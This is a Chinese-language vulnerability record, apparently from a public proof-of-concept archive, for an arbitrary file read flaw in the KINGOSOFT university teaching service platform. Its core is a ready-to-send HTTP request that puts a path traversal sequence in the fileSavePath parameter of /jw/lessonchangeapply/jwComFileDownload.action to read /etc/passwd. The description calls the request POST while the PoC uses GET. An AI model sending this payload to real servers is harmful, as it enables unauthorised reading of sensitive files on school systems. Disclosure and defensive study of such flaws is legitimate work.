---
title: KINGOSOFT高校智慧校园教学综合服务平台 /jw/lessonchangeapply/jwComFileDownload.action 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: KINGOSOFT
published: '2025-11-21'
poc: Public
language: http
source: https://gobysec.net/updates#KINGOSOFT
biupoc_url: https://poc.biu.life/ti/CPzslIS7ce794ljJzwDYpt0PlC7JkMmuOCaNUzydbKIEjvdsHO6-j071ykImqt3N2e-VqqnTB40oNezf6EnKdzu-B_XtPJdrrY_0YLXcKfV8_oQW1cLqb5xkih2VPL6-YlAGQMmL478UsdOutfUCP5yJZmqyj34rClB_L53uOHTXUDEpVh2M6QfBoiVoJyyN
references:
- https://www.gm7.org/archives/12523
---

# KINGOSOFT高校智慧校园教学综合服务平台 /jw/lessonchangeapply/jwComFileDownload.action 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CPzslIS7ce794ljJzwDYpt0PlC7JkMmuOCaNUzydbKIEjvdsHO6-j071ykImqt3N2e-VqqnTB40oNezf6EnKdzu-B_XtPJdrrY_0YLXcKfV8_oQW1cLqb5xkih2VPL6-YlAGQMmL478UsdOutfUCP5yJZmqyj34rClB_L53uOHTXUDEpVh2M6QfBoiVoJyyN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：KINGOSOFT
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

KINGOSOFT高校智慧校园教学综合服务平台存在任意文件读取漏洞，攻击者可通过向/jw/lessonchangeapply/jwComFileDownload.action发送包含路径遍历字符（../../）的POST请求，读取服务器上的敏感文件。

## PoC

```http
GET /jw/lessonchangeapply/jwComFileDownload.action?fileSavePath=../../../../../../../etc/passwd&name= HTTP/1.1
```

独立文件：[`pocs/2025/2025_kingosoft高校智慧校园教学综合服务平台-jw-lessonchangeapply-jwcomfiledownload-action-文件读取漏洞.http`](../../pocs/2025/2025_kingosoft高校智慧校园教学综合服务平台-jw-lessonchangeapply-jwcomfiledownload-action-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#KINGOSOFT
- https://www.gm7.org/archives/12523
